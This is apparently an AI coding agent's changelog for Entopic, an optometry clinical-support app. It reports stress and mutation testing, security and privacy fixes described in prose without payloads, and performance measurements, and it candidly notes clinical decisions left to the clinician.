Fixed. Several similar mappings are clinical calls, not bugs, so I listed them
for you in `NEEDS_REVIEW.md` rather than change them.

### One bad field could switch off the red flags
I fed the engine every field of a visit, one at a time, with the wrong kind of
value (a number, an empty box, a list). **130 of 3,668 runs crashed**, and a
crash happened *before* the red-flag stage — the alert box was simply empty,
which looks exactly like "nothing to worry about". A visit saved by an older
version without a symptoms list was worse: IOP 45 with an RAPD raised **no alert
and no error**.

Now the engine reads through a "safe view" of the visit, every stage is
isolated, and if the differential can't be built you are told so in a banner
while the red flags still run. If the red-flag rules themselves can't run, that
is an **urgent** banner — never an empty box. 3,668 runs: 0 crashes, 0 lost
alerts. Two safety gates also named conditions that don't exist ("PVD",
"Keratitis"); PVD is fixed, Keratitis is a question for you.

### Also
- `npm test` was accidentally running the mutation tester as a test (its file
  name matched the pattern). One of its deliberately-broken copies of my new
  code looped forever and hung the suite. Tests now run from `tests/` only; the
  mutation tester is `npm run mutation`, with a one-minute limit per mutant.
- The token registry never read the exam boxes' keyword lists, so a finding you
  could only *type* was listed as unreachable. Fixed.
- `js/engine.js` stays under its size limit: the input readers moved to
  `js/engine-inputs.js` and the next-test recommender to
  `js/engine-next-tests.js`.

**Tests:** 1,338 pass (26 new). Every new test was run against the previous
version first and **failed there** — 22 of 22 — so they prove the fixes, not
just the new code.

---

## 2026-08-21 — Maximum-level stress testing: 22 real defects, and one benchmark that was lying to us.

Full report: `docs/PHASE11_STRESS_REPORT.md`.

You asked for everything that needs improvement to be stress tested as hard as
possible and then improved. I built nine new adversarial harnesses and attacked
eight areas that had **no adversarial coverage at all**. Twenty-two real defects
came out. Four of them could have harmed a patient or published one.

### The ones that mattered most

**A "de-identified" research export could carry free text.** The protection was
a list of which FIELDS get copied — it never checked what was IN them. A symptom
or a slit-lamp finding that arrived from a restored backup or another device
travelled out of the device intact. I proved it by planting a marker and finding
it in the export. Values are now checked against the same lists your dropdowns
offer; anything unrecognised is withheld, and the count is kept so your numbers
stay honest.

**A published risk score could be produced for a patient nobody assessed.** A
crafted record could make every question in a clinical scale read as "answered
yes", skipping the guard that refuses to score an incomplete scale — the exact
failure that module exists to prevent. The same trick could make any signed-in
account an administrator, give a student the competency sign-off power, and mark
a perfectly healthy device as "corrupt" (which stops every save in the clinic).

**A crafted condition name could run code inside the app** — where every patient
record and your unlocked vault live. Six places, including the red-flag alert
box, the one thing this app must never get wrong. Proven in a real browser.

**Garbage in a dry-eye questionnaire produced a confident "Severe Dry Eye."** A
single unreadable value made the score come out as nonsense and land in the
worst band. A negative value came out as "Normal" — which is the direction that
sends someone home.

**"Penicillin allergy" was read as the patient TAKING penicillin.** The parser
only looked for words like "allergy" BEFORE the drug name, so the ordinary way
it is written down was misread — inventing an exposure and losing the allergy.

**You could be locked out of your own records by using a better browser.** An
account created on an older device could never be opened on a newer one, with
the correct password. Same bug in the admin login.

**One patient's data could be written into another patient's record** when
syncing between devices.

### The benchmark was measuring itself

The storage benchmark never loaded the per-visit storage you already have, so
every number it has ever shown you described the OLD code. Its own fake storage
was also written in a way that gets slower as it fills, which a real browser
does not — that alone made it look 600× worse than reality. **I nearly reported
"your app will hang for 7 minutes on startup" as a real defect. It was 0.7
seconds.**

With the measurement fixed, a genuine problem appeared and is now fixed:

| Saving a whole clinic's visits | before | after |
|---|---|---|
| 1,000 visits | 350 ms | **38 ms** |
| 9,000 visits | 30 seconds | **0.4 seconds** |

And the honest numbers finally show the per-visit storage doing its job:
looking up one patient's visits went from 170 ms to **5 ms**.

### Two things I attacked hard and could not break

Worth saying, because "we tested it and it held" is a result:

- **Red flags reach the screen.** 44 checks: every red-flag rule still paints a
  visible alert with the reasoning map hidden, the knowledge base emptied, a
  store corrupt, and buried under contradicting evidence. The urgent box is
  always above the differential.
- **What you print is safe.** An unmeasured eye still never prints as "plano",
  a genuine plano still does, an unfillable prescription still says so, and the
  report still frames the engine as advisory rather than as a diagnosis.

### Fifteen times I was wrong

Every one is written into the test that made the mistake, because a safety test
that lies is worse than one that does not run. The worst: my first privacy run
reported "all clear" while the code under test was withholding *everything* —
the tests passed because there was nothing there to leak. There are now ten
positive controls that make that impossible to repeat.

### What still needs you

Unchanged and still yours: **394 of 394 conditions are clinically unverified**,
and 48 thresholds plus 18 red-flag rules are unverified. One new question: a
part-finished dry-eye questionnaire can now report how many answers it actually
has — whether it should refuse to show a severity below some number of answers
is a clinical call, and I have not invented one.


## 2026-08-14 (later) — Making the student's Study screen easy to understand.

You asked for the student UI to be easier to understand. The Study tab had
grown to **nine cards of equal weight**, stacked with no grouping and no obvious
place to begin — scannable only if you read every one.

**What changed (the interface is evolved, not replaced — all nine cards are
still there):**

- **Three named sections** now group the cards so the screen is scannable at a
  glance:
  - **Practise** — simulation, OSCE circuit, quiz, full practice exam
  - **My progress** — competency logbook, feedback over time, analytics
  - **Learn & reference** — study casebook, the full condition library
- **One clear starting point.** A brand-new student (nothing practised yet) sees
  a single prominent banner: *"New here? Start with a guided simulation"* with
  one button that starts a guided case. It disappears the moment they have any
  history, so it never nags a returning student — verified in a real browser
  both ways.
- Tightened a couple of the wordier card descriptions.

I also **split the Study tab out of `app.js` into its own file**
(`js/ui-study.js`). `app.js` had crossed the size line the project's own guard
enforces — a file that big has more than one reason to change — so this is the
same bounded extraction used before for the patient list and the competency UI.
No behaviour changed; the screen renders identically, now from a file with one
job.

**Verified:** a new `tools/e2e/student-ui.js` signs up a real student, lands on
the Study tab, and checks the three groups are present and in order, the
starting-point banner shows for a new student and vanishes for a returning one,
and the banner's button actually launches a guided simulation — 13 checks, all
in a real browser. Full suite 1,227 pass; the other e2e journeys, the
adversarial harness and the audit all still green.

---

## 2026-08-14 — "Why is there a hemianopia in there without anything?" — the glass box was misrepresenting the engine.

You entered almost nothing and found an occipital-stroke hemianopia sitting in
the reasoning view, and reasonably asked why the engine was suggesting a stroke
out of nowhere.

**It wasn't.** I checked the engine hard: the actual differential was correct.
With one symptom ("half the vision is missing") it lists **Homonymous
Hemianopia** and nothing else. The occipital-stroke entry is *deliberately
excluded*, because it needs two hallmark findings and only one was present.

The fault was in the **glass-box reasoning view**, not the diagnosis. That panel
shows every condition the engine *scored* — which is correct and the whole point
of a glass box; you should be able to ask "what did you consider and rule out?"
But it printed the top five with **no line separating "in the differential" from
"considered and rejected."** So a 7% also-ran sat there looking like a
suggestion. That is a trust-destroying way to be transparent.

**What I changed:**
- The reasoning view now draws a clear divider: everything above it is in the
  differential; everything below is labelled **"Considered and NOT in the
  differential — scored under 15%"**, dimmed, with the reason in plain words
  ("1 required finding absent") instead of the old "req:1/2" shorthand.
- I did **not** hide the low scorers. Hiding them would make the glass box lie
  by omission — the honest fix is to show the working *and* mark the line.

**Two structural bugs that let this happen, both fixed:**
- The display cut-off (15%) was defined *inside* the scoring code where the flow
  map couldn't see it, so the flow map had no idea which conditions were being
  shown to you and which weren't. It's now one shared value; a test proves the
  number the screen prints is the engine's actual cut-off.
- One condition name in that panel was being written to the screen **without
  escaping** — the same class of hole I fixed elsewhere in Phase 9. Condition
  names can arrive from imported knowledge-base files, so a booby-trapped name
  could have run code. Now escaped, with a test that proves it.

I audited the rest of the engine while I was in there: all **394** conditions
are reachable, every required finding maps to something the app can actually
produce, there are no orphaned tokens and no duplicate conditions. A blank exam
produces an empty differential and nothing else — verified. **8 new tests**
(`tests/flowmap-honesty.test.js`); full suite 1,227 pass.

### Where the admin panel is, and how to get in

Sign in (not create account) with:

- **Username:** `entopic-admin`
- **Password:** the published default (no longer printed in the repository; since
  v1.7.7 the app makes you replace it at the first admin sign-in)

An **Admin** tab then appears across the top. It holds: deployment-readiness
checklist, on-device record encryption, backend connection, encrypted
backup/restore, the clinical-review queues (age brackets, red-flag rules,
thresholds — all awaiting your sign-off), knowledge-drift replay, the knowledge
base editor, storage tools, and **Change admin password**.

**Change that password immediately** — it is a shared default printed in this
file, and it is a client-side convenience lock, not real security (that arrives
with the backend). The panel already flags it as the default until you change
it.

## 2026-08-10 — Phase 10: a whole feature was finished, tested, and unreachable.

Full report: `docs/PHASE10_EDUCATION_REPORT.md`.

### What I found

Entopic has had a complete competency and supervisor sign-off system since
Phase 2. It works. It has sixteen passing tests. **Nothing in the app has ever
called it.**

A student could not record that an encounter demonstrated a skill. A supervisor
could not sign anything off. The Teaching tab showed a grey "Coming with shared
accounts" badge where the feature should have been, saying it was waiting on the
cloud backend.

That reason was only half right. Reviewing students' logbooks *across separate
accounts and sites* does need the backend. But **supervising a student doesn't**
— that happens at the chair, with you standing next to them, on one machine. No
network involved, and it's the moment your judgement is sharpest. That half was
buildable the whole time, so I built it.

The uncomfortable part: the test suite was green throughout. Sixteen tests
checked that the functions behave correctly; none checked that anything calls
them. **A feature can be entirely correct and entirely absent at the same time**,
and a test count can't tell you which you have.

### Then my own first fix shipped broken too

I wired the sign-off queue to a permission called `supervise` — which turned out
not to exist in the permissions table. An undeclared permission silently means
"no", so the queue was invisible to everyone, faculty included. I'd made the
same class of mistake I'd just written up.

The unit tests passed, because they fake the permission check. Running the real
page in a real browser caught it on the first try. That browser run is now a
permanent part of the project (`tools/e2e/competency-journey.js`), because it
caught something no unit test could.

### The part that matters most for safety

Entopic can generate **simulated cases** and **practice patients**. A logbook
that couldn't tell those apart from real patients would let a student hand an
examining body simulated work as clinical experience — a misrepresentation the
software itself would have caused.

So:

- Every entry records whether it was simulated **at the moment it's created**,
  not by looking the visit up later (the visit may be archived by then).
- The exported logbook labels each entry in words — `SIMULATED — not a real
  patient` — and states the real/simulated split in its header.
- The claim form warns the student *before* they fill it in, not after.
- When it can't tell, it **assumes simulated**. Mislabelling real work is an
  annoyance; mislabelling simulated work is a false claim of clinical
  experience in front of an examiner.
- By default, simulated work is recorded and shown but **does not** count
  towards a competency being met — because under-counting is visible and
  correctable, while over-counting asserts a competence nobody assessed on a
  patient.

That last one is a **switch, not a rule**. Whether simulation is acceptable
evidence is your programme's decision, not mine, so it's a setting a course lead
turns on — and the logbook records which rule produced its numbers.

### What I deliberately did NOT build

No competency list. No pass mark. No weightings. No minimum case counts. No
progression rule. Those are institutional, they differ by university and
regulator, and inventing them would be worse than having none — a programme
would map its teaching to a standard nobody accredited.

Faculty import their real framework as a JSON file. There's a downloadable
**blank template** with an empty items list, and the app *refuses to import it*
until a human has filled it in. That refusal is deliberate: a template
pre-filled with plausible-looking competencies is exactly how a made-up standard
gets adopted by accident.

### Feedback that adds up over time

A single free-text box per sign-off is how feedback becomes "Good" — which tells
a student nothing and shows a department nothing. Now a supervisor rates seven
separate dimensions, notes one strength and one thing to work on, and the
student sees the **pattern across every encounter**: which axes are recurring
concerns, which are improving, and every action they've been asked to take.

It calls something a *recurring* concern only when it's been flagged more than
once — one bad afternoon isn't a persistent gap, and a label used that loosely
gets ignored. It won't claim a trend from fewer than four ratings.

A supervisor can agree a **lower** level than the student claimed, and the app
says plainly that this is the assessment, not a rejection. Both are kept, so the
student can see the gap between their self-assessment and yours. That gap is the
whole point of supervised training.

### Four smaller bugs, found by writing the tests

- **Improvement actions could come back in the wrong order.** Timestamps only go
  down to the millisecond, so two sign-offs made in quick succession tied — and
  the "newest first" list the student reads was then in arbitrary order. Now
  tie-broken by creation order.
- **An empty permission check** sat in the sign-off function: it looked like a
  guard and enforced nothing. Replaced with a comment stating the honest
  position, because a fake guard is worse than none.
- **A storage type that was declared but never checked.** I added a `boolean`
  type for the new setting; it would have silently accepted *any* value. Now
  implemented, with a test that every declared type is genuinely enforced.
- **One of my own tests couldn't fail.** The security test for the sign-off
  button passed whether or not the escaping was there. I rewrote it and then
  *removed the escaping to confirm the test goes red* before restoring it.

### Verified, not assumed

1,214 unit tests pass. 35 browser checks on the real page pass, including:
import a framework → reload → claim evidence by clicking → confirm a student is
denied the sign-off queue → supervisor rates seven dimensions → student sees the
action → simulated work signed off does **not** count → the exported logbook
labels both entries correctly and leaks no visit id. The 46-attack adversarial
harness and the 29-check patient journey both still pass.

### Five things I need you to confirm

None of these blocks anything — I picked a defensible default for each and made
every one a setting. But they're yours to decide, not mine:

1. Should a **clinician** be able to sign off competencies, or only faculty? I
   allowed both, because on placement the supervisor is a practising optometrist.
2. Should **simulated** work count towards competencies? Off by default.
3. Are the **seven feedback dimensions** right for your programme?
4. Is a **three-point** rating scale right, or does your assessment use five?
5. Should *recurring* need **two** flags, or more?

### Still true, still not fixed

Permission checks are UI-only — they hide a control, they don't prevent an
action (ADR-010). Until the backend enforces it, a signed competency is
trustworthy because a supervisor was physically there. That's the biggest
remaining gap in this area and it's backend work.

And no student or supervisor has actually used any of this yet. It's verified
against its specification, not against a real teaching clinic — which is a
different and better kind of evidence.

---

## 2026-08-08 — Phase 9: the interface audit. One security hole, two accessibility blockers, one dishonest badge.

I audited the whole interface layer by running it in a real browser rather than
reading the code. Five real problems, all fixed. Two of my own first readings
were wrong and I've left the corrections in, because they're the useful part.

### The one that could have misled you clinically

The sync badge said **"Live sync (encrypted) · last 09:13:38"** while records
were sitting on the device unsent. I measured it: one patient and one visit
demonstrably not sent, badge still green and reassuring, with a timestamp that
implies everything is up to date.

If you closed your laptop looking at that, you'd reasonably believe the day's
work was safely off the device. It wasn't. The mistake in the code was treating
*a live connection* as *an empty outbox* — but sends are delayed, can fail, and
are skipped entirely when you're offline, and in every one of those cases the
badge stayed green.

It now says **"⏳ 2 record(s) NOT yet sent"** and turns amber. A fully synced
clinic still reads clean green — a warning that's always on is a warning nobody
reads.

### A real security hole in patient records

Patient **age** and **sex** were being written into the page without being made
safe, while the name and MRN right next to them were. I proved it was
exploitable: a record with a booby-trapped age field ran code inside the app —
where every patient record and your unlocked encryption live.

You could never have typed that in; the age box only accepts numbers. But a
**restored backup, an imported file, or a record synced from another device**
sets those fields directly, and nothing checked them. Fixed in all three places
it appeared, including the printed report.

### The exam was unusable by keyboard

Two accessibility problems, both serious:

- **Every form field was invisible to a screen reader.** Each has a visible
  label on screen, but it wasn't connected to its box, so the reader just said
  "edit text" — no way to know if it was the patient's name or their eye
  pressure.
- **The 22-step exam navigation could not be reached by keyboard at all.**
  Anyone who can't use a mouse — including clinicians with a hand injury —
  simply could not move between exam steps.

Both fixed, and **nothing looks different**. Not one colour, size or position
changed. Clicking a label now also focuses its box, which helps everyone.

I should be straight with you: this is now correct *mechanically*, but I have
not tested it with an actual screen reader. That's the biggest thing in this
report I can't yet vouch for.

### The patient list was getting slow

Opening the home screen took **254 milliseconds with 500 patients** — and it got
disproportionately worse as you added more (10× the patients cost 42× the time).
Now **16 ms**, and it scales properly. Same information, same appearance.

### Two things I got wrong

I initially thought the app was leaking memory across a working day — the raw
numbers looked alarming. Forcing a proper cleanup showed most of it was just
garbage waiting to be collected. **The app is stable across a full day**; 1,000
screen redraws left it flat.

I also flagged the diagnosis panel as broken on tablets. It isn't — it's a
deliberate slide-out drawer, and I confirmed the red-flag alerts are still
reachable there.

1,177 tests pass. Full detail in `docs/PHASE9_FRONTEND_REPORT.md`, including
what I still can't verify.

## 2026-08-08 — A full patient journey now runs itself, start to finish

Until now, every automated test checked one piece in isolation, and the only
test of the *whole workflow* was me driving a browser by hand. That's a real
gap: pieces that each work alone can still break where they join.

There's now an automated test (`tools/e2e/patient-journey.js`) that performs a
complete clinic visit in a real browser, exactly as it happens on a device:

  register a patient → do the exam → get the differential → a red flag appears
  and fires → record the diagnosis → save → complete the visit → **close and
  reopen the app** → find the patient again → start a follow-up

24 checks, all passing, and it runs fully offline (the only thing it ever tries
to fetch is the cosmetic fonts, which it doesn't need). Two checks matter most:

- **A completed visit survives closing and reopening the app** — the whole
  point of a record system, now proven end to end rather than assumed.
- **On a follow-up, the patient's history carries forward but no examination
  finding does.** Last visit's diabetes and family history appear; last visit's
  IOP reading, RAPD finding, and diagnosis do NOT. That's a core safety rule —
  a stale measurement presented as today's would be dangerous — and it's now
  verified through the real save/reload/follow-up chain, not just in a unit
  test.

This closes one of the two things I'd flagged as not-yet-done in the Phase 8
report. The other — testing against a live cloud server — still needs
infrastructure that doesn't exist yet.

## 2026-08-08 — Storage mutation testing: two more gaps, and a tool that lied to me twice

I turned the "break it on purpose" testing onto the storage layer — the part
that holds your patient records. It found two gaps, both now fixed. But the
more useful story is about the tool.

### The tool told me everything was fine. Twice. It was wrong both times.

My mutation tool has a filter that decides whether a deliberately-introduced
bug actually matters (many don't — some code changes genuinely change nothing).
For the storage layer, that filter reported a perfect score: no real problems.

I didn't believe it, and checked by hand. It had missed two real gaps, because
the filter simply never exercised the code paths where they lived. I fixed the
filter, re-ran, got another perfect score — and found *another* miss the same
way. The filter's "round-trip" check ended by re-reading the records, which
happened to wipe the very warning flag the bug raised, hiding it.

I'm telling you this because it's the whole point of how I try to work: **a
green checkmark is not proof.** A tool that only checks what it thinks to check
will happily report success over a real problem. The fix isn't to trust the
tool more — it's to keep hand-checking until the tool earns the trust.

### The two gaps (both low severity, both closed)

- A save landing at the exact instant after opening a patient's chart could
  have been wrongly refused, with a scary "cannot read records" banner, on a
  perfectly healthy device. This was a latent gap in a safety guard, not
  something you'd have hit today — but it's the kind of thing that becomes a
  real bug after an unrelated edit, so it now has a test.
- A rarely-used internal path for adding a new visit wasn't checked at all.

Neither could have affected your data as the code stands. Both are now pinned
so they can't quietly break later.

1,164 tests pass. Storage mutation testing scores 100% — and this time I've
hand-verified enough of the survivors to actually mean it. Detail and the
honest write-up of the tool's two misses are in the Phase 8 report.

## 2026-08-08 — More mutation testing: two more real gaps, one false alarm I caught myself

I widened the "break the code on purpose" testing from 24 deliberate bugs to
120. The suite caught **59 of 60** that actually mattered — a 98% score, which
is genuinely strong. But three things came out of it worth telling you about.

### Two more real gaps, both now closed

**The hypopyon alert could be deleted and no test would notice.** This one is
subtle and I want to be precise: an urgent alert *still fired* if you deleted
it, so a patient with a hypopyon would still be flagged — no safety failure.
But the specific, clear wording *"Hypopyon present — URGENT referral"* would be
silently replaced by a generic differential line, *"Hypopyon Uveitis, match
76"*, which reads like a probability, not an instruction. The 17 hand-written
red-flag alerts are your deterministic safety layer; each now has a test pinning
its exact wording.

**The engine could ignore every family history a clinician enters** — of
glaucoma, retinal detachment, diabetes — and every test still passed. The
effect is small (family history nudges the weighting, it's not a red flag),
which is exactly why it slipped through. Now tested.

### The false alarm — and why I'm telling you

My mutation tool first reported a *third* gap. When I checked it by hand, it was
wrong: the tool wasn't running one of the relevant test files, so it "found" a
hole that a test actually catches perfectly well. A tool that invents problems
that don't exist is its own kind of dishonesty, so I fixed the tool to run the
complete set of engine tests, and re-checked. The two gaps above are real and
survived even the corrected, stricter check.

I'm flagging this because it's the same discipline I've been applying to the
product: a confident wrong answer is worse than an honest "I don't know." That
applies to my own tools too.

1,162 tests pass. The full detail, including the corrected mutation numbers and
an updated defect register, is in `docs/PHASE8_VERIFICATION_REPORT.md`.

## 2026-08-08 — Phase 8: I broke the code on purpose to see if the tests would notice

You have 1,142 tests. That proves the tests pass. It does not prove they would
*catch a bug*. So I built two things to find out, and both are re-runnable:

    node tools/audit-test-quality.js    looks for tests that pass either way
    node tools/mutation-test.js         breaks the code deliberately

### The finding that matters

I changed one `&&` to `||` in the red-flag rules — the line that says "flashes
AND floaters". **Every single one of your 1,126 tests still passed.**

With that one-character bug in place, a patient reporting **floaters only**
gets an urgent red banner reading *"Flashes + floaters — rule out retinal tear
/ detachment"* — naming a symptom they never mentioned.

Why nothing caught it: every alert test you have asks *"does the alarm go off
when it should?"* Almost none asks *"does it stay quiet when it should?"* That
second question is the one that matters for trust. An alarm that describes
things the patient doesn't have is exactly how a clinician learns to stop
reading alarms — and then misses a real one.

Fixed, with 15 new tests. And I proved they work by putting the bug back: three
of them fail, and pass again when it's removed.

### What else the audits found

**Good news, honestly.** Out of 1,117 tests scanned, only **2** could pass while
the feature is broken, and both are harmless. That is a better result than I
expected and better than most codebases I would expect to see.

**One structural weakness.** 74 tests (about 7%) check the *text* of the code
rather than what it does. That sounds pedantic until it bites — and it bit this
week: when I moved the save logic during the storage change, one of those tests
failed even though the behaviour was perfect. A test that breaks when nothing
is wrong teaches people to silence it. I converted the worst offender and logged
the rest.

**No flaky tests.** I ran the whole suite five times and the timing-sensitive
ones ten times each. Zero failures.

### The blunt answers

You asked me to be blunt, so:

- **Can I prove Entopic works correctly?** I can prove it does what it was told
  to do. I cannot prove what it was told is clinically right — because nobody
  has checked. That is still 394 conditions waiting on you.
- **Most dangerous untested thing?** Cloud sync against a real server. It is
  the only path that could move one clinic's records to another, and it has
  never run outside a test stub.
- **Would I pilot it?** Yes — supervised, a clinician reading every output, on
  non-urgent cases, with cloud sync off. The offline side is genuinely solid.
- **Real patient records?** Yes for one encrypted device with backups. No with
  cloud sync on.
- **Commercial release?** **No** — and not because of the engineering. Because
  a clinical tool whose clinical content has never been reviewed by a clinician
  cannot be sold. That is a governance blocker, and it is yours to clear.

The full detail is in `docs/PHASE8_VERIFICATION_REPORT.md`, including a release
checklist you can hand to anyone.

## 2026-08-08 — Saving is now ~100x faster, and archiving watches for you

Both of the things you approved. And one serious bug I found while testing
them, which I would not have found by reasoning about the code.

### Saving one visit no longer rewrites every visit

Every visit for every patient lived in one big block. Changing one field meant
rewriting the whole clinic. Measured, on a full device:

| | before | after |
|---|---|---|
| saving the open visit | **104.5 ms** | **0.021 ms** |
| opening a patient's chart | 29.6 ms | 0.9 ms |
| reading everything (export, sync) | 30.1 ms | 28.4 ms |

Each visit is now its own record. The last row is the trade and it is the right
way round: reading everything happens on export and backup, never while you are
typing.

It costs about **5% more space**, which moves the ceiling from ~1,900 visits to
~1,800. Automatic archiving now covers that.

The conversion happens once, by itself, the next time you open the app. It
writes the new copy, **reads every record back to check it**, and only then
considers the old copy redundant — and it keeps the old copy until it has
proved the new one is complete. If anything goes wrong at any point, your
device is left exactly as it was and carries on working.

### Archiving now watches, and tells you

When the device passes 70% full — or 1,200 visits — you get a banner saying how
many visits could be moved and roughly how much room that frees. At most once a
week, and only when archiving would actually help: if everything is inside your
three-year retention floor it stays quiet rather than raising an alarm you
cannot act on.

**It stops one click short of doing it.** I want to be straight about why,
because you asked for automatic. Archiving ends in a file you must keep, and a
web browser cannot put a file anywhere — it can only offer a download, into
whatever folder the browser picks, which may be silently blocked and may be
cleared later. Fully automatic archiving would mean removing records from your
device having written their only other copy somewhere nobody chose and nobody
checked. That is not archiving; it is deletion with a download attached.

So the remembering is automatic. The agreeing is yours, once per archive. If
you want it to go further than that, tell me and I will — but I did not want to
make that call for you.

### The bug: encryption would have left every visit readable on disk

This is the one that matters, and it only appeared because I ran the real thing
in a browser instead of trusting the tests.

Splitting the records into one file each meant the encryption code no longer
knew where they all were — it was working from a fixed list written when there
were four. So turning encryption on would have:

- left **every examination you have ever recorded sitting on the disk in plain
  readable text**, while the app told you the device was encrypted; and
- made those records unreadable to the app at the same time.

A privacy failure and a data failure from the same hard-coded list. Fixed: the
vault now looks at what is actually stored rather than a list somebody has to
remember to update. Seven new tests use real encryption and check the actual
bytes on disk for readable clinical text.

**No device was ever in this state** — the split and encryption changes are
being released together, and encryption is off by default until you turn it on.

1,126 tests pass. 46 stress attacks hold.

## 2026-08-08 — You were right: I did half the job. Here is the other half.

You asked me two things: **fix the pending issues**, and **stress test it**. I
did the stress test, fixed what it found, and reported back as though the work
were complete. It wasn't — six named items were still sitting there, and I'd
even listed them to you myself the session before. Worse, I ended that report
with "nothing here needs a decision from you", which papered over exactly that.

Here is the honest state of each, and what I've now done.

### First: a wrong number I gave you

I told you saving takes **180 ms** at a full clinic, and **2.5 seconds** at
5,000 visits. **Both were wrong.** The benchmark averaged its runs, so one
garbage-collection pause dragged the whole figure — and I quoted the outlier to
you as a measurement.

Re-measured properly (median, with the worst case reported separately):

| | reading records | saving |
|---|---|---|
| 500 visits | 9 ms | 22 ms |
| **1,900 visits (full)** | **37 ms** | **90 ms** |
| 5,000 visits | 133 ms | 250–600 ms, occasionally 2.5 s |

So saving at a full clinic is **90 ms, not 180 ms** — better than I said. And
the 5,000-visit problem isn't that it's slow, it's that it's **unpredictable**:
usually fine, occasionally a multi-second freeze. That's the real argument for
fixing it, and it's a better argument than the one I gave you.

The benchmark now reports the median and the worst-in-twenty separately, so a
noisy result announces itself instead of being averaged into something
plausible. This was my own Phase 7 rule — "predictability matters more than
benchmarks" — and I'd broken it.

### Done: you can now see why a device is slow

The performance audit scored observability **3 out of 10**, for a blunt reason:
if you'd rung me saying "the laptop in room 2 has got slow", there was
*nothing to look at*. Every figure I'd ever quoted came from a benchmark on a
developer machine, which tells you nothing about the actual computer.

There's now a panel in **Account → "How fast is this device?"** showing, for
this computer, how long the differential takes, how long a save takes, how long
opening a chart takes, and how long the app takes to appear. Two columns:
what usually happens, and what happens on the bad one-in-twenty — because the
usual figure is what a device does when nothing is wrong.

It records **durations only.** No patient, no finding, no diagnosis, ever — and
there's a test that fails the build if that function ever grows the ability to
record anything else, because these numbers travel in backup files. It's also
included in a backup export, so a slow clinic can send you the file they
already know how to make instead of being talked through developer tools.

### Done: clinics no longer reconnect in a stampede

When the sync server restarts, every clinic's browser lost its connection at
the same moment — and then all of them reconnected **exactly 8 seconds later,
together**, which is the worst possible moment for a server that has just come
back up. Each device now waits a randomised, growing interval, so they arrive
spread out. Nothing about a consultation depends on this; it's about whether
the server survives its own restart once there are many clinics.

### Done: a wrong number shown to clinicians

The archive screen told you this browser holds "roughly 3,000 patients". The
measured figure is **~1,900 visits** — and that estimate predated the
benchmark. It was wrong in the direction that matters: it told a clinic it had
years of headroom when it has months.

### Not done, and why — these need your call or more time

| | status |
|---|---|
| **Write only the changed record when saving** | **Needs your go-ahead.** It's the real fix for the 5,000-visit unpredictability, but it changes how records are laid out on disk — the kind of change that's hard to reverse, so per our own rules I'm not making it unilaterally. ~1.5 weeks. |
| **Faster chart opening (an index)** | Measured, and it turns out **the index wouldn't help.** Opening a chart costs 37 ms, of which 36 ms is reading the file and 0.1 ms is finding the patient. Indexing the 0.1 ms is pointless. It only becomes worth doing as part of the change above — so I'm not building it separately. |
| **Turn archiving on automatically** | Not done. This decides when a patient's records stop being on the device, which is a retention decision and yours, not mine. I'd suggest: prompt automatically at 70% full, never archive silently. Say the word. |
| **Self-host the fonts** | Not done. Needs the font files downloaded and committed (~1 MB) and a licence check. The 12-second stall is already fixed; this removes the last two external hosts. |

I should have told you all of this last time instead of implying it was
finished.

---

## 2026-08-08 — I tried to break it on purpose. Six things broke. All six are fixed.

You asked me to stress it to extremes and break things deliberately so the
hidden flaws come out. I built an adversarial harness — `node
tools/stress/attack.js`, 46 attacks — that feeds the real code the worst input
I could construct from everything the seven audits had taught me about where
the seams are. It is not a test suite; a test asks "does it do the right
thing", this asks "what does it take to make it do the wrong thing quietly".

**Twelve attacks landed on the first run. Six were real defects. Six were my
attacks being wrong** — and I've said which is which below, because an attack
that manufactures a false alarm wastes your attention just as badly as a bug
that hides.

### 1. The speed-up I shipped yesterday could make the app lie about saving

This is the serious one, and it was my own code from the previous session.

Yesterday I made reading records ~20,000× faster by remembering the last read
instead of re-reading. The catch was that it handed back **the same copy**
everyone else was holding. So:

> you save a visit → the save **fails** (the device is full) → the app
> correctly puts up the red "THIS DEVICE HAS STOPPED SAVING" banner → and then
> every check of *what actually got saved* still sees the unsaved visit,
> because it's reading the copy in memory, not the disk.

That is precisely the moment this product must not be wrong. I've **removed the
speed-up.** I checked whether it could be made safe — handing back a *copy*
each time — and measured that: copying is **slower than just re-reading**
(753 ms vs 645 ms). There is no clever version.

And the size it was optimising can't actually happen. The browser runs out of
room at ~1,900 visits, and at that size a plain re-read is **39 ms**. It was
buying nothing real in exchange for the storage layer being able to lie.

What you'll notice: at a full clinic (1,900 visits) saving takes **180 ms**
instead of 47 ms. Not perceptible in use. The proper fixes for save speed —
writing only the record that changed, rather than all of them — are still on
the list and don't have this flaw.

### 2. One stray line of JavaScript could silently delete most of a diagnosis

The worst finding, and it had nothing to do with clinical logic.

The engine used ordinary lookup tables to hold "which conditions rule out which
others". A quirk of JavaScript means such a table will answer **any** question
if a single global property exists anywhere on the page — from a browser
extension, a future library, one sloppy line. When I planted one, the engine
took a correct differential of **four conditions and returned one unrelated
one**. Same patient, same input. Nothing thrown, nothing logged, no way for you
to know.

Fixed structurally: those tables now cannot inherit anything. The same class of
bug would also have bitten if a clinician had ever named a personal condition
something like `constructor` — that's closed too.

I also **split the exclusion stage into its own file**
(`js/engine-exclusions.js`). It's the only stage that *removes* a possible
diagnosis, and it deserves to be readable on its own rather than buried in the
middle of a 2,300-line file.

### 3. Records could be destroyed by a migration with no way back

Migrations are the code that rewrites every record when the format changes.
They take an "undo" snapshot first — but only of the stores they *declare*. A
migration that quietly wrote a store it hadn't declared wrote outside the
snapshot, and the undo was a **silent no-op**. My test migration deleted every
patient and the rollback restored nothing.

Now: writing an undeclared store is **refused** and the whole run rolled back.

### 4. "Restore from the pre-migration snapshot" was an instruction nobody could follow

While testing the above I found the snapshots were being written, and listed,
and referred to in error messages — *and there was no code anywhere that could
put one back.* The recovery path for the most destructive operation in the
product was a sentence advising you to do something impossible.

There's now a real one (`migrationSnapshotRestore`). It restores every store
the snapshot holds, refuses to write over a damaged store, and — this matters —
**puts the migration ledger back too**, so an undone migration counts as
pending again rather than being skipped forever while your records sit in the
old format.

### 5. Two smaller ones

- Damage in the **middle** of a large record store is caught, and writing over
  it stays blocked (confirmed, not assumed).
- The threshold checker only ever read one engine file, so moving code between
  files could have made a live clinical number look dead. It now follows the
  real load order.

### What did NOT break — and I tried hard

- **Red flags fired every time**: on their own; buried under reassuring normal
  findings; with the record full of garbage; with a hostile clinician-authored
  condition built specifically to suppress them; and inside a knowledge base
  inflated fifty-fold.
- Every registered token fired at once (an impossible patient) — sane
  differential, correctly ordered, alerts intact.
- 10,000 findings and 10,000 symptoms on one visit — no hang, no crash.
